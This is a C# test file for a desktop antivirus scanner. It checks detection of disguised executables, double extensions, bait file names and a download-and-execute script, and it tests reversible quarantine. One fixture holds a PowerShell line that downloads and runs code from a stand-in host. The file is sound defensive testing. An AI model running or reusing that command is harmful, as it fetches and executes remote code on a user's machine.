using SentinelCore.Desktop;

namespace SentinelCore.ReadTests;

// DESK-28: antivirus scan over disposable fixtures only, no real samples.
internal static class AntivirusScanTests
{
    private static int index;
    private static void Check(bool ok, string label)
    {
        index++;
        if (!ok) throw new InvalidOperationException("DESK-28 failed: " + label);
        Console.WriteLine($"PASS: {index:D2}/10 {label}");
    }

    internal static void Run()
    {
        var baseDir = Path.Combine(Path.GetTempPath(), "sc-desk28-" + Guid.NewGuid().ToString("N"));
        var quarantine = Path.Combine(baseDir, "QuarentenaAntivirus");
        Directory.CreateDirectory(baseDir);
        try
        {
            string Make(string name, byte[] bytes)
            {
                var path = Path.Combine(baseDir, name);
                File.WriteAllBytes(path, bytes);
                return path;
            }
            var benign = Make("documento.txt", "ola mundo"u8.ToArray());
            var scan = AntivirusScan.Scan(benign, default);
            Check(scan.Accepted && scan.Verdict == "sem-sinais" && scan.Sha256.Length == 64,
                "benign chosen file hashed no findings not clean verdict");

            var disguised = Make("foto.jpg", [(byte)'M', (byte)'Z', 1, 2, 3]);
            Check(AntivirusScan.Scan(disguised, default).Verdict == "alto-risco",
                "mz executable disguised as document high risk");

            var doubled = Make("nota.pdf.exe", [(byte)'M', (byte)'Z', 1]);
            Check(AntivirusScan.Scan(doubled, default).Findings
                    .Any(f => f.Rule == "extensao-dupla"),
                "double extension document executable flagged");

            var script = Make("instalar.ps1",
                "iex (New-Object Net.WebClient).DownloadString('https://exemplo.invalid/x')"u8.ToArray());
            Check(AntivirusScan.Scan(script, default).Verdict == "suspeito",
                "script download execute pattern suspected");

            var bait = Make("boleto.exe", [(byte)'M', (byte)'Z', 1]);
            Check(AntivirusScan.Scan(bait, default).Findings
                    .Any(f => f.Rule == "nome-isca"),
                "financial bait name executable flagged");

            Check(!AntivirusScan.Scan(Path.Combine(baseDir, "ausente.exe"), default).Accepted,
                "missing file unavailable never clean");

            var flaggedScan = AntivirusScan.Scan(disguised, default);
            var moved = AntivirusScan.Quarantine(quarantine, disguised, flaggedScan.Sha256, default);
            Check(moved.Accepted && !File.Exists(disguised) &&
                  Directory.GetFiles(Path.Combine(quarantine, moved.SessionId!)).Length == 2,
                "flagged file quarantined reversible manifest preserved");

            var restored = AntivirusScan.Undo(quarantine, moved.SessionId!, default);
            Check(restored.Accepted && File.Exists(disguised),
                "quarantine undo restores exact file");

            var diverged = AntivirusScan.Quarantine(quarantine, benign,
                new string('0', 64), default);
            Check(!diverged.Accepted && File.Exists(benign),
                "hash divergence never quarantined");

            Check(!AntivirusScan.Undo(quarantine, "../fora", default).Accepted,
                "quarantine undo traversal session refused");

            Console.WriteLine("DESK-28 antivirus scan quarantine: 10 tests passed.");
        }
        finally
        {
            try { Directory.Delete(baseDir, true); } catch { }
        }
    }
}
